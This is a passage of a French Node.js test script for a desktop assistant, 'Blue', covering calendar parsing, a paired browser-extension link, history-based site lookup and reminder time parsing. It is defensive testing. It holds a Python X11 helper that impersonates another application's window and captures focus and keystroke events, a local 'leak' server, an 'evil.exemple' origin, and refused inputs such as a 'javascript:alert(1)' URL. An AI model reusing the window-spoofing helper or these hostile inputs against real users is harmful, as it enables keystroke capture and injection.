  const r = await new Promise(ok => { const rq = http.get(url, { timeout: 8000 }, rp => { let t = ''; rp.on('data', c => t += c); rp.on('end', () => ok({ statut: rp.statusCode, lieu: rp.headers.location, texte: t })); }); rq.on('timeout', () => rq.destroy()); rq.on('error', e => ok({ statut: 0, texte: String(e.message) })); });
  return r.statut === 302 && r.lieu && (n || 0) < 3 ? suivre(new URL(r.lieu, url).toString().replace('//localhost', '//127.0.0.1'), (n || 0) + 1) : r;
};
/* sous Linux (X11), une fausse fenêtre d'une autre application, avec la classe (WM_CLASS) qu'on lui donne : x y largeur
   hauteur nom classe ; elle prend le focus du clavier, et dit chaque clic et chaque touche qu'elle reçoit ; « fin » sur
   son entrée la ferme */
const FAUSSE_FENETRE = String.raw`
import ctypes, json, select, sys
x11 = ctypes.cdll.LoadLibrary('libX11.so.6')
V = ctypes.c_void_p; UL = ctypes.c_ulong
x11.XOpenDisplay.restype = V; x11.XOpenDisplay.argtypes = [ctypes.c_char_p]
x11.XDefaultRootWindow.argtypes = [V]; x11.XDefaultRootWindow.restype = UL
x11.XCreateSimpleWindow.argtypes = [V, UL, ctypes.c_int, ctypes.c_int, ctypes.c_uint, ctypes.c_uint, ctypes.c_uint, UL, UL]; x11.XCreateSimpleWindow.restype = UL
class CLASSE(ctypes.Structure): _fields_ = [('res_name', ctypes.c_char_p), ('res_class', ctypes.c_char_p)]
x11.XSetClassHint.argtypes = [V, UL, ctypes.POINTER(CLASSE)]
x11.XSelectInput.argtypes = [V, UL, ctypes.c_long]; x11.XMapRaised.argtypes = [V, UL]; x11.XSync.argtypes = [V, ctypes.c_int]
x11.XSetInputFocus.argtypes = [V, UL, ctypes.c_int, UL]; x11.XConnectionNumber.argtypes = [V]; x11.XPending.argtypes = [V]; x11.XNextEvent.argtypes = [V, V]
x11.XSetErrorHandler.argtypes = [V]; IGNORER = ctypes.CFUNCTYPE(ctypes.c_int, V, V)(lambda a, b: 0); x11.XSetErrorHandler(ctypes.cast(IGNORER, V))
d = x11.XOpenDisplay(None)
x, y, w, h = [int(v) for v in sys.argv[1:5]]
f = x11.XCreateSimpleWindow(d, x11.XDefaultRootWindow(d), x, y, w, h, 0, 0, 0xffffff)
c = CLASSE(sys.argv[5].encode(), sys.argv[6].encode()); x11.XSetClassHint(d, f, ctypes.byref(c))
x11.XSelectInput(d, f, (1 << 0) | (1 << 2) | (1 << 17))
x11.XMapRaised(d, f); x11.XSync(d, 0)
# le focus, une fois la fenêtre à l'écran (un gestionnaire de fenêtres la montre quand il veut)
fd = x11.XConnectionNumber(d); ev = (ctypes.c_long * 24)(); montree = False
for i in range(60):
    while x11.XPending(d):
        x11.XNextEvent(d, ctypes.byref(ev)); montree = montree or ctypes.cast(ev, ctypes.POINTER(ctypes.c_int))[0] == 19
    if montree: break
    select.select([fd], [], [], 0.05)
x11.XSetInputFocus(d, f, 2, 0); x11.XSync(d, 0)
print(json.dumps({'pret': True}), flush=True)
while True:
    while x11.XPending(d):
        x11.XNextEvent(d, ctypes.byref(ev)); t = ctypes.cast(ev, ctypes.POINTER(ctypes.c_int))[0]
        if t in (2, 4): print(json.dumps({'recu': 'touche' if t == 2 else 'clic'}), flush=True)
    r = select.select([fd, sys.stdin], [], [], 0.5)[0]
    if sys.stdin in r:
        l = sys.stdin.readline()
        if not l or l.strip() == 'fin': break
`;

(async () => {
  await new Promise(r => faux.listen(0, '127.0.0.1', r));
  await new Promise(r => fauxClaude.listen(0, '127.0.0.1', r));
  await new Promise(r => fauxMicrosoft.listen(0, '127.0.0.1', r));
  await new Promise(r => serveurFuite.listen(0, '127.0.0.1', r)); fuiteVue = 'http://127.0.0.1:' + serveurFuite.address().port + '/fuite';
  if (!ONLY_0A3 && !ONLY_0B && !ONLY_1A && !ONLY_1B && !ONLY_1C) {
  console.log('═══ L\'AGENDA : LE LECTEUR .ICS (dans Node seul)');
  var A = null; try { A = require(path.join(__dirname, '..', 'bureau', 'agenda.cjs')); } catch (e) { }
  if (!A) chk(false, 'le lecteur .ics (bureau/agenda.cjs) est là');
  else {
    const evts = A.lire(ICS_ESSAI), U = Date.UTC;
    const de = (titre, l) => l.filter(o => o.titre === titre).map(o => o.debut);
    /* des événements uniques : l'heure de Paris, un nom de fuseau Windows, l'UTC et sa durée, des jours entiers ; l'alarme et l'annulé ne comptent pas */
    const n1 = A.entre(evts, U(2026, 10, 1), U(2026, 10, 6)), reunion = n1.find(o => o.titre === 'Réunion d\'équipe'), conges = n1.find(o => o.titre === 'Congés'), appel = n1.find(o => o.titre === 'Appel avec Lomé');
    chk(evts.length === 12 && reunion && reunion.debut === U(2026, 10, 3, 8, 30) && reunion.fin === U(2026, 10, 3, 9, 30) && reunion.lieu === 'Salle B, 2e étage' && de('Dentiste', n1)[0] === U(2026, 10, 3, 13) && appel && appel.debut === U(2026, 10, 3, 17) && appel.fin === U(2026, 10, 3, 18)
      && conges && conges.journee && conges.debut === new Date(2026, 10, 2).getTime() && conges.fin === new Date(2026, 10, 5).getTime() && !n1.some(o => /Annulé|alarme/.test(o.titre)),
      'le lecteur .ics : l\'heure de Paris, un fuseau au nom Windows, l\'UTC et sa durée, les jours entiers ; l\'alarme et l\'événement annulé n\'y sont pas', n1.map(o => [o.titre, new Date(o.debut).toISOString()]));
    /* les répétitions : par semaine, à 9 h de Paris avant et après le changement d'heure, sans la date retirée, l'occurrence déplacée à sa place ; un nombre ; une date de fin comprise */
    const n2 = A.entre(evts, U(2026, 9, 19), U(2026, 10, 12)), point = de('Point du matin', n2);
    chk(point.includes(U(2026, 9, 22, 7)) && point.includes(U(2026, 9, 26, 8)) && !point.includes(U(2026, 10, 5, 8)) && !point.includes(U(2026, 10, 9, 8)) && de('Point du matin (décalé)', n2)[0] === U(2026, 10, 9, 10)
      && de('Cure', n2).join() === [U(2026, 10, 1, 7), U(2026, 10, 2, 7), U(2026, 10, 3, 7)].join() && de('Un jour sur deux', n2).join() === [U(2026, 9, 28, 11), U(2026, 9, 30, 11), U(2026, 10, 1, 11), U(2026, 10, 3, 11)].join(),
      'les répétitions : chaque lundi et jeudi à 9 h, changement d\'heure compris, sans la date retirée, l\'occurrence déplacée à sa place ; trois fois (COUNT) ; un jour sur deux jusqu\'à sa date de fin', { point: point.map(t => new Date(t).toISOString()), cure: de('Cure', n2).length, deux: de('Un jour sur deux', n2).length });
    /* le 2e mardi du mois, le dernier jour du mois (deux fois), une fête chaque année */
    const n3 = A.entre(evts, U(2026, 11, 1), U(2027, 3, 1)), marie = n3.find(o => o.titre === 'Fête de Marie');
    chk(de('Club de lecture', n3).join() === [U(2026, 11, 8, 17), U(2027, 0, 12, 17), U(2027, 1, 9, 17), U(2027, 2, 9, 17)].join() && de('Bilan du mois', n3).join() === String(U(2026, 11, 31, 9)) && marie && marie.journee && marie.debut === new Date(2027, 2, 10).getTime(),
      'le 2e mardi de chaque mois, le dernier jour du mois deux fois seulement, une fête chaque année', { club: de('Club de lecture', n3).map(t => new Date(t).toISOString()), bilan: de('Bilan du mois', n3).length, marie: !!marie });
  }
  if (A) {
    /* le fil d'une réunion (13/11/2026) : ses participants, et le lien pour la rejoindre, seulement vers un service de réunion connu */
    const evt = l => ['BEGIN:VEVENT', 'DTSTART:20261114T140000Z', 'DTEND:20261114T150000Z'].concat(l, ['END:VEVENT']);
    const lus = A.entre(A.lire(['BEGIN:VCALENDAR'].concat(
      evt(['SUMMARY:Comité', 'ORGANIZER;CN=Kafui:mailto:kafui@exemple.fr', 'ATTENDEE;CN=Paul;ROLE=REQ-PARTICIPANT:mailto:paul@exemple.fr', 'ATTENDEE:MAILTO:Awa@exemple.fr', 'ATTENDEE:mailto:paul@exemple.fr', 'ATTENDEE:mailto:pas une adresse',
        'DESCRIPTION:Rejoignez : https://faux.exemple/teams.microsoft.com/x puis https://teams.microsoft.com/l/meetup-join/19%3ameeting_abc/0?context=%7b%7d.']),
      evt(['SUMMARY:Imitations', 'DESCRIPTION:http://teams.microsoft.com/a https://teams.microsoft.com.faux.exemple/b https://utilisateur:secret@teams.microsoft.com/c https://teams.microsoft.com:8443/d']),
      evt(['SUMMARY:Zoom', 'LOCATION:https://entreprise.zoom.us/j/123456789']),
      evt(['SUMMARY:Outlook', 'DESCRIPTION:https://meet.google.com/abc-defg-hij', 'X-MICROSOFT-SKYPETEAMSMEETINGURL:https://teams.microsoft.com/l/meetup-join/le-bon']),
      ['END:VCALENDAR']).join('\r\n')), Date.UTC(2026, 10, 14), Date.UTC(2026, 10, 15)), de = t => lus.find(o => o.titre === t) || {};
    chk((de('Comité').invites || []).join() === 'kafui@exemple.fr,paul@exemple.fr,Awa@exemple.fr' && de('Comité').lien === 'https://teams.microsoft.com/l/meetup-join/19%3ameeting_abc/0?context=%7b%7d' && de('Imitations').lien === '' && (de('Imitations').invites || []).length === 0
      && de('Zoom').lien === 'https://entreprise.zoom.us/j/123456789' && de('Outlook').lien === 'https://teams.microsoft.com/l/meetup-join/le-bon',
      'le lecteur .ics rend les participants d\'un rendez-vous (une fois chacun) et son lien de réunion : en https, vers Teams, Zoom, Meet ou Webex seulement (ni une imitation du nom, ni un mot de passe dans l\'adresse), celui que la messagerie pose passant d\'abord', lus.map(o => [o.titre, o.invites, o.lien]));
  }
  console.log('═══ LE LIEN AVEC LE NAVIGATEUR (dans Node seul)');
  {
    /* le propriétaire, 14/11/2026 : « remplir de formulaire, naviguer sur internet depuis mon navigateur, scroller ». Le
       lien (bureau/navigateur.cjs) n'accepte qu'une extension (son origine) sur 127.0.0.1, appairée par un code de
       6 chiffres ; il ne garde que l'empreinte du jeton ; il ne fait que des commandes d'une liste fermée */
    let Nv = null; try { Nv = require(path.join(__dirname, '..', 'bureau', 'navigateur.cjs')); } catch (e) { }
    if (!Nv) chk(false, 'le lien avec le navigateur (bureau/navigateur.cjs) se charge');
    else {
      const portNv = (+process.env.BLUE_PORT || 8095) + 8, crypto = require('crypto'), net = require('net');
      let garde = null; const lienNv = Nv.lien({ port: portNv, essai: true, lire: () => garde, garder: o => { garde = o; } });
      await lienNv.demarrer();
      /* un client WebSocket minimal : l'origine et l'hôte qu'on veut, des trames masquées */
      const client = (origine, hote) => new Promise(ok => {
        const s = net.connect(portNv, '127.0.0.1'), cle = crypto.randomBytes(16).toString('base64'), recus = []; let tampon = Buffer.alloc(0), ouvert = false;
        const envoyer = o => { const d = Buffer.from(JSON.stringify(o)), m = crypto.randomBytes(4), n = d.length, h = n < 126 ? Buffer.from([0x81, 0x80 | n]) : Buffer.from([0x81, 0x80 | 126, n >> 8, n & 255]); const x = Buffer.alloc(n); for (let i = 0; i < n; i++) x[i] = d[i] ^ m[i & 3]; s.write(Buffer.concat([h, m, x])); };
        s.on('data', d => {
          tampon = Buffer.concat([tampon, d]);
          if (!ouvert) { const i = tampon.indexOf('\r\n\r\n'); if (i < 0) return; ouvert = /^HTTP\/1\.1 101/.test(tampon.slice(0, i).toString()); tampon = tampon.slice(i + 4); ok({ ouvert: ouvert, envoyer: envoyer, recus: recus, fermer: () => s.destroy(), ferme: () => s.destroyed }); }
          while (tampon.length >= 2) { let n = tampon[1] & 127, p = 2; if (n === 126) { n = tampon.readUInt16BE(2); p = 4; } if (tampon.length < p + n) break; const op = tampon[0] & 15, d2 = tampon.slice(p, p + n); tampon = tampon.slice(p + n); if (op === 1) { try { recus.push(JSON.parse(d2.toString())); } catch (e) { } } }
        });
        s.on('error', () => { }); s.on('close', () => { if (!ouvert) ok({ ouvert: false, recus: recus, ferme: () => true }); });
        s.write('GET /navigateur HTTP/1.1\r\nHost: ' + (hote || '127.0.0.1:' + portNv) + '\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: ' + cle + '\r\nSec-WebSocket-Version: 13\r\n' + (origine ? 'Origin: ' + origine + '\r\n' : '') + '\r\n');
      });
      const attendreQue = async (f, ms) => { for (let t = 0; t < (ms || 3000) && !f(); t += 25) await attendre(25); return f(); };
      const ORI = 'chrome-extension://abcdefghijklmnopabcdefghijklmnop';
      const page = await client('http://evil.exemple'), sans = await client(''), hote = await client(ORI, 'evil.exemple:' + portNv);
      const faux = await client(ORI); faux.envoyer({ type: 'bonjour', jeton: 'au hasard' }); await attendreQue(() => faux.recus.length);
      const { code } = lienNv.appairer();
      const mauvais = await client(ORI); mauvais.envoyer({ type: 'appairer', code: code === '000000' ? '111111' : '000000' }); await attendreQue(() => mauvais.recus.length);
      const bon = await client(ORI); bon.envoyer({ type: 'appairer', code: code }); await attendreQue(() => bon.recus.length);
      const jeton = (bon.recus[0] || {}).jeton || '', gardeVu = garde ? Object.assign({}, garde) : null;
      const reutilise = await client(ORI); reutilise.envoyer({ type: 'appairer', code: code }); await attendreQue(() => reutilise.recus.length);
      /* une commande : elle arrive à l'extension, qui répond */
      const enCours = lienNv.commande('lire', { max: 1000 });
      await attendreQue(() => bon.recus.some(m => m.type === 'commande'));
      const cmd = bon.recus.find(m => m.type === 'commande') || {};
      bon.envoyer({ type: 'reponse', id: cmd.id, ok: true, resultat: { titre: 'Essai', champs: [] } });
      const lu = await enCours.catch(e => ({ erreur: e.message }));
      const refusees = await Promise.all([lienNv.commande('evaluer', { code: '1+1' }), lienNv.commande('aller', { url: 'javascript:alert(1)' }), lienNv.commande('aller', { url: 'https://moi:mdp@exemple.fr' }), lienNv.commande('remplir', { champs: Array.from({ length: 81 }, (_, i) => ({ i: i, etiquette: 'x', valeur: 'y' })) }), lienNv.commande('defiler', { sens: 'nulle part' })].map(p => p.then(() => 'acceptée', e => e.message)));
      /* le même jeton depuis une autre extension : refusé ; depuis la sienne : la connexion d'avant cède sa place */
      const autre = await client('chrome-extension://zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz'); autre.envoyer({ type: 'bonjour', jeton: jeton }); await attendreQue(() => autre.recus.length);
      const retour = await client(ORI); retour.envoyer({ type: 'bonjour', jeton: jeton }); await attendreQue(() => retour.recus.length); await attendreQue(() => bon.ferme(), 1500);
      const etatNv = lienNv.etat();
      lienNv.oublier(); const oublie = garde;
      [faux, mauvais, bon, reutilise, autre, retour].forEach(c => { try { c.fermer(); } catch (e) { } });
      lienNv.arreter();
      chk(!page.ouvert && !sans.ouvert && !hote.ouvert && (faux.recus[0] || {}).type === 'refus' && (mauvais.recus[0] || {}).type === 'refus' && /^[0-9a-f]{64}$/.test(jeton)
        && !!gardeVu && gardeVu.origine === ORI && gardeVu.empreinte === Nv.empreinte(jeton) && !JSON.stringify(gardeVu).includes(jeton) && oublie === null && (reutilise.recus[0] || {}).type === 'refus',
        'le lien avec le navigateur : une page web, une connexion sans origine ou vers un autre hôte ne s\'y relient pas ; un jeton inventé, un mauvais code et un code déjà servi sont refusés ; le bon code donne un jeton, dont seule l\'empreinte est gardée, avec l\'origine ; l\'oubli efface ce qui est gardé', { page: page.ouvert, sans: sans.ouvert, hote: hote.ouvert, faux: faux.recus, mauvais: mauvais.recus, reutilise: reutilise.recus, jeton: jeton.length });
      chk(cmd.quoi === 'lire' && cmd.args && cmd.args.max === 1000 && lu && lu.titre === 'Essai' && refusees.every(x => x !== 'acceptée') && (autre.recus[0] || {}).type === 'refus' && (retour.recus[0] || {}).type === 'bienvenue' && bon.ferme() && etatNv.relie && etatNv.appaire,
        'une commande va à l\'extension reliée et sa réponse revient ; une commande hors de la liste, une adresse javascript: ou avec identifiant, trop de champs, un sens inconnu sont refusés ici ; le jeton ne vaut que pour son extension, et la nouvelle connexion remplace l\'ancienne', { cmd, lu, refusees, autre: autre.recus, retour: retour.recus, etatNv });
      /* (02/12/2026, le propriétaire : « pourquoi blue ne propose pas qu'on valide cela pour faire simple ? ») l'extension de
         Blue (son identifiant vient de la clé de son manifeste) se présente seule et n'est reliée que pendant les minutes qui
         suivent le « Relier » validé dans Blue ; une autre extension, ou avant, ou après : rien ; Firefox garde le code */
      try {
      let manif = {}; try { manif = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'navigateur', 'manifest.json'), 'utf8')); } catch (e) { }
      const idB = Nv.idDeCle(manif.key), ORIB = 'chrome-extension://' + idB; let gardeA = null, relies = 0, decouvertes = 0;
      const lienA = Nv.lien({ port: portNv, essai: true, auto: Nv.originesDe(idB), relie: () => { relies++; }, decouverte: () => { decouvertes++; }, lire: () => gardeA, garder: o => { gardeA = o; } });
      await lienA.demarrer();
      /* (02/12/2026, son essai : chargée hors de ces minutes, elle restait muette) hors des minutes, Blue l'apprend
         (`decouverte`) pour proposer de la relier, une fois par dix minutes au plus */
      const tot = await client(ORIB); tot.envoyer({ type: 'decouverte' }); await attendreQue(() => tot.ferme(), 1500);
      const tot2 = await client(ORIB); tot2.envoyer({ type: 'decouverte' }); await attendreQue(() => tot2.ferme(), 1500);
      const decouvertesAvant = decouvertes;
      lienA.appairer();
      const autreExt = await client(ORI); autreExt.envoyer({ type: 'decouverte' }); await attendreQue(() => autreExt.recus.length);
      const sienne = await client(ORIB); sienne.envoyer({ type: 'decouverte' }); await attendreQue(() => sienne.recus.length);
      const jetonA = (sienne.recus[0] || {}).jeton || '', etatA = lienA.etat();
      const encore = await client(ORIB); encore.envoyer({ type: 'decouverte' }); await attendreQue(() => encore.ferme() || encore.recus.length, 1500);
      [tot, tot2, autreExt, sienne, encore].forEach(c => { try { c.fermer(); } catch (e) { } });
      lienA.arreter();
      chk(decouvertesAvant === 1 && decouvertes === 1 && tot2.recus.length === 0 && tot2.ferme(),
        'l\'extension de Blue qui se présente hors des minutes du « Relier » (chargée plus tard) : fermée sans bruit, mais Blue l\'apprend pour proposer de la relier, une fois par dix minutes au plus (le propriétaire, 02/12/2026, son essai)', { decouvertesAvant, decouvertes, tot2: tot2.recus });
      chk(/^[a-p]{32}$/.test(idB) && tot.recus.length === 0 && tot.ferme() && (autreExt.recus[0] || {}).type === 'refus' && /code/.test((autreExt.recus[0] || {}).raison || '') && (sienne.recus[0] || {}).type === 'appaire' && /^[0-9a-f]{64}$/.test(jetonA)
        && !!gardeA && gardeA.origine === ORIB && gardeA.empreinte === Nv.empreinte(jetonA) && relies === 1 && etatA.relie && !etatA.attente && !encore.recus.some(m => m.type === 'appaire'),
        'relier sans code : l\'extension de Blue (son identifiant, fixé par la clé de son manifeste) se présente seule et n\'est reliée qu\'après le « Relier » validé dans Blue, une fois ; avant, elle est fermée sans bruit ; une autre extension apprend qu\'il lui faut le code', { idB, tot: tot.recus, autreExt: autreExt.recus, sienne: (sienne.recus[0] || {}).type, gardeA, relies, etatA, encore: encore.recus });
      } catch (e) { chk(false, 'relier sans code : ' + String(e && e.message || e).slice(0, 200)); }
    }
  }
  console.log('═══ L\'EXTENSION POUR FIREFOX AUSSI (dans Node seul)');
  {
    /* le propriétaire, 18/11/2026 : « l'extension du navigateur pour Firefox ». Le même code pour Chrome, Edge et Firefox :
       le manifeste donne le service worker (Chrome, Edge) et la page d'événements (Firefox), l'identifiant de Firefox, sa
       version minimale et ce qu'elle collecte (rien) ; le code n'appelle que des API que Firefox a aussi ; l'accès aux
       pages, que Firefox peut ne pas avoir accordé, se demande d'un clic dans sa fenêtre et se vérifie avant de lire.
       Aucun Firefox ici pour l'essayer vraiment : le vrai Chromium plus bas charge le même manifeste. */
    const dN = path.join(__dirname, '..', 'navigateur'), lireN = n => { try { return fs.readFileSync(path.join(dN, n), 'utf8'); } catch (e) { return ''; } };
    let mf = {}; try { mf = JSON.parse(lireN('manifest.json')); } catch (e) { }
    const fond = lireN('fond.js'), app2 = lireN('appairage.js'), htm = lireN('appairage.html'), g = (mf.browser_specific_settings || {}).gecko || {};
    const apis = [...new Set((fond + app2).match(/chrome\.[a-zA-Z]+(?:\.[a-zA-Z]+)?/g) || [])].sort();
    const PERMISES = ['chrome.alarms.create', 'chrome.alarms.onAlarm', 'chrome.permissions', 'chrome.permissions.contains', 'chrome.permissions.request', 'chrome.runtime.getManifest', 'chrome.runtime.onInstalled', 'chrome.runtime.onMessage', 'chrome.runtime.onStartup', 'chrome.runtime.sendMessage', 'chrome.scripting.executeScript', 'chrome.storage.local', 'chrome.tabs.create', 'chrome.tabs.goBack', 'chrome.tabs.goForward', 'chrome.tabs.query', 'chrome.tabs.reload', 'chrome.tabs.update', 'chrome.history.search', 'chrome.windows.update'];
    chk(mf.manifest_version === 3 && mf.background && mf.background.service_worker === 'fond.js' && JSON.stringify(mf.background.scripts) === '["fond.js"]' && +mf.minimum_chrome_version >= 121
      && /^[a-z0-9._-]+@[a-z0-9._-]+$/.test(g.id || '') && parseFloat(g.strict_min_version) >= 128 && JSON.stringify((g.data_collection_permissions || {}).required) === '["none"]'
      && apis.every(a => PERMISES.includes(a)) && /chrome\.permissions\.contains\(\{ origins: \['<all_urls>'\] \}\)/.test(fond) && /addEventListener\('click', \(\) => \{ chrome\.permissions\.request\(TOUT\)/.test(app2) && /id="permettre"/.test(htm),
      'l\'extension se charge aussi dans Firefox (128 et plus) : le manifeste donne le service worker et la page d\'événements, l\'identifiant de Firefox et ce qu\'elle collecte (rien) ; son code n\'appelle que des API que Firefox a aussi ; l\'accès aux pages se demande d\'un clic s\'il manque, et se vérifie avant de lire une page', { mf, apis: apis.filter(a => !PERMISES.includes(a)) });
  }
  console.log('═══ UN SITE RETROUVÉ PAR SON NOM, DANS L\'EXTENSION (dans Node seul)');
  {
    /* le propriétaire, 02/12/2026 : « ouvre [le portail de son entreprise] … normalement l'adresse doit être dans l'historique de mon
       navigateur ». L'extension (0.3.0, la permission « history ») compare elle-même les onglets et l'historique au nom
       dit : seules les pages qui le portent partent vers Blue, une par site, sans leurs paramètres ni leur ancre (un jeton
       de session peut s'y trouver). Son code tourne ici avec un faux navigateur (des onglets, un historique inventés). */
    const dN = path.join(__dirname, '..', 'navigateur'); let mf = {}, ext = null, err = '';
    const onglets = [{ id: 1, windowId: 1, title: 'Boîte de réception', url: 'https://courriel.exemple/boite?dossier=1' }, { id: 2, windowId: 1, title: 'Servix24 Self Service Portal', url: 'https://aide.exemple/wm/#/accueil?jeton=secret-onglet' }];
    const historique = [{ title: 'Servix24 Self Service Portal', url: 'https://aide.exemple/wm/?session=secret-historique#/ticket/12', visitCount: 40, typedCount: 2 }, { title: 'Servix24 : nouveau ticket', url: 'https://aide.exemple/wm/app/ticket?id=77', visitCount: 3 },
      { title: 'Recette du flan', url: 'https://cuisine.exemple/flan', visitCount: 9 }, { title: 'Servix 24, avis des clients', url: 'https://avis.exemple/servix-24', visitCount: 1 }, { title: 'Compte', url: 'https://jean:motdepasse@prive.exemple/servix24', visitCount: 5 }, { title: 'Servix24 (ancien)', url: 'ftp://vieux.exemple/servix24', visitCount: 2 }];
    const demandes = [], cree = [], actives = [], devant = [];
    const faux = {
      runtime: { getManifest: () => ({ version: 'essai' }), sendMessage: async () => {}, onMessage: { addListener() {} }, onStartup: { addListener() {} }, onInstalled: { addListener() {} } },
      alarms: { create() {}, onAlarm: { addListener() {} } }, storage: { local: { get: async () => ({}), set: async () => {}, remove: async () => {} } },
      tabs: { query: async q => q && q.active ? [onglets[0]] : onglets.slice(), create: async o => { cree.push(o.url); return { id: 9, windowId: 1 }; }, update: async (id, o) => { actives.push([id, o]); return {}; } },
      windows: { update: async (id, o) => { devant.push(id); return {}; } }, history: { search: async q => { demandes.push(q); return historique.slice(); } }
    };
    try { mf = JSON.parse(fs.readFileSync(path.join(dN, 'manifest.json'), 'utf8')); ext = new Function('chrome', 'WebSocket', fs.readFileSync(path.join(dN, 'fond.js'), 'utf8') + '\n;return { chercher: chercher, faire: faire };')(faux, function () {}); } catch (e) { err = String(e && e.message || e); }
    try {
      const exact = await ext.chercher('Servix24'), dicte = await ext.chercher('servis 24'), rien = await ext.chercher('zebulon'), court = await ext.chercher('ab');
      const sansH = await new Function('chrome', 'WebSocket', fs.readFileSync(path.join(dN, 'fond.js'), 'utf8') + '\n;return { chercher: chercher };')(Object.assign({}, faux, { history: undefined }), function () {}).chercher('Servix24');
      const tout = JSON.stringify([exact, dicte, sansH]);
      chk((mf.permissions || []).includes('history') && /^0\.[3-9]\./.test(mf.version || '') && exact.pages.length === 2 && exact.pages[0].url === 'https://aide.exemple/wm/' && exact.pages[0].ouvert === true && exact.pages[0].titre === 'Servix24 Self Service Portal' && exact.pages[1].url === 'https://avis.exemple/servix-24'
        && dicte.pages.length === 2 && dicte.pages[0].url === 'https://aide.exemple/wm/' && rien.pages.length === 0 && court.pages.length === 0 && !/secret|jeton|session|motdepasse|ftp:|flan|courriel/.test(tout)
        && sansH.sansHistorique === true && sansH.pages.length === 1 && sansH.pages[0].ouvert === true && demandes.length >= 2 && demandes.every(q => q.text === ''),
        'l\'extension retrouve un site par son nom parmi les onglets et l\'historique : une page par site, l\'onglet ouvert d\'abord, sans paramètres ni ancre (un jeton n\'en sort pas) ; un nom dicté de travers (« servis 24 » pour « Servix24 ») le retrouve par ses cinq premières lettres ; rien d\'autre de l\'historique ne sort ; sans la permission, les onglets seuls, et elle le dit',
        { err, version: mf.version, exact, dicte, rien, court, sansH, demandes: demandes.length });
      /* une adresse à ouvrir : un onglet déjà ouvert dessus revient devant au lieu d'un deuxième ; sinon un nouvel onglet ; la fenêtre du navigateur vient devant */
      const repris = await ext.faire('aller', { url: 'https://aide.exemple/wm/', reprendre: true }), nCree = cree.length, neuf = await ext.faire('aller', { url: 'https://ailleurs.exemple/', reprendre: true });
      /* une recherche sur un site déjà ouvert (`memeSite`) se fait dans son onglet, pas dans un nouveau ni à la place d'une autre page */
      const nA = actives.length, nC = cree.length, dansLeSien = await ext.faire('aller', { url: 'https://aide.exemple/wm/recherche?q=gta6', memeSite: true }), ailleursS = await ext.faire('aller', { url: 'https://videos.exemple/resultats?q=gta6', memeSite: true });
      const memeSiteOk = dansLeSien.deja === true && actives.slice(nA).some(x => x[0] === 2 && x[1].url === 'https://aide.exemple/wm/recherche?q=gta6' && x[1].active === true) && ailleursS.deja !== true && cree.slice(nC).join() === 'https://videos.exemple/resultats?q=gta6';
      const Nv = require(path.join(__dirname, '..', 'bureau', 'navigateur.cjs')), val = (q, a) => { try { return Nv.valider(q, a); } catch (e) { return 'refus'; } };
      chk(repris.deja === true && nCree === 0 && actives.some(x => x[0] === 2 && x[1].active === true) && neuf.deja !== true && cree[0] === 'https://ailleurs.exemple/' && devant.length === 4 && memeSiteOk && val('aller', { url: 'https://aide.exemple/', memeSite: true }).memeSite === true
        && JSON.stringify(val('chercher', { q: '  Servix24  ' })) === '{"q":"Servix24"}' && val('chercher', { q: 'ab' }) === 'refus' && val('chercher', { q: 'x'.repeat(61) }) === 'refus' && val('chercher', {}) === 'refus'
        && val('aller', { url: 'https://aide.exemple/wm/', reprendre: true }).reprendre === true && val('aller', { url: 'https://aide.exemple/' }).reprendre === false && val('lire', { diag: true }).diag === true && val('lire', {}).diag === false,
        '« ouvre … » d\'un site déjà ouvert ramène son onglet devant au lieu d\'en ouvrir un deuxième, sinon un nouvel onglet, la fenêtre du navigateur devant ; une recherche sur un site déjà ouvert se fait dans son onglet ; côté Blue, la commande « chercher » ne prend qu\'un nom de 3 à 60 caractères', { repris, neuf, cree, actives, devant, dansLeSien, ailleursS });
    } catch (e) { chk(false, 'un site retrouvé par son nom, dans l\'extension : ' + String(e && e.message || e).slice(0, 200), { err }); }
  }
  console.log('═══ LES MOTS DU TEMPS D\'UN RAPPEL (dans Node seul)');
  {
    /* le propriétaire, 12/11/2026 : « rappel qui ne fonctionne pas encore bien ». Avant, seuls « dans N minutes/heures »,
       « à 15h » et « demain à 9h » étaient compris : « dans 2h30 », « demain matin », « lundi à 9h » (qui donnait aujourd'hui),
       « à 9 heures » (qui laissait « eures » dans le texte), « à midi »… répondaient « Quand ? » ou se trompaient */
    let Q = null; try { Q = require(path.join(__dirname, '..', 'bureau', 'quand.js')); } catch (e) { }
    if (!Q) chk(false, 'les mots du temps (bureau/quand.js) se chargent');
    else {
      const now = new Date(2026, 10, 13, 10, 0), j = (mo, d, h, mi) => new Date(2026 + (mo < 10 ? 1 : 0), mo, d, h, mi || 0).getTime(), rel = min => now.getTime() + min * 6e4;
      const CAS = [['dans 10 minutes', rel(10)], ['dans 2h30', rel(150)], ['dans une demi-heure', rel(30)], ['dans un quart d\'heure', rel(15)], ['dans 1 heure et demie', rel(90)], ['dans 5 mn', rel(5)], ['dans vingt-cinq minutes', rel(25)],
        ['dans 3 jours', j(10, 16, 10)], ['à 15h', j(10, 13, 15)], ['à 9 heures', j(10, 14, 9)], ['à 9:30', j(10, 14, 9, 30)], ['à 8h du soir', j(10, 13, 20)], ['à midi et demi', j(10, 13, 12, 30)], ['à minuit', j(10, 14, 0)],
        ['ce soir', j(10, 13, 18)], ['cet après-midi', j(10, 13, 14)], ['demain', j(10, 14, 9)], ['demain soir à 8h', j(10, 14, 20)], ['après-demain à 14h', j(10, 15, 14)], ['lundi à 9h', j(10, 16, 9)], ['vendredi', j(10, 20, 9)],
        ['le 15 novembre à 10h', j(10, 15, 10)], ['le 2 janvier', j(0, 2, 9)], ['le 20 à 14h', j(10, 20, 14)], ['le 20/11 à 14h', j(10, 20, 14)], ['la semaine prochaine', j(10, 16, 9)], ['le bus de 8h15 demain à 7h', j(10, 14, 7)]];
      const faux = CAS.filter(([t, v]) => Q.lire(t, now).quand !== v).map(([t, v]) => [t, new Date(v).toString().slice(0, 21), Q.lire(t, now).quand && new Date(Q.lire(t, now).quand).toString().slice(0, 21)]);
      const textes = ['Rappelle-moi dans 2h30 de sortir le linge', 'rappelle-moi demain d\'appeler Paul à 18h30', 'à 9 heures de relancer Awa'].map(t => Q.lire(t, now).reste);
      chk(!faux.length && textes.join('|') === 'Rappelle-moi de sortir le linge|rappelle-moi d\'appeler Paul|de relancer Awa',
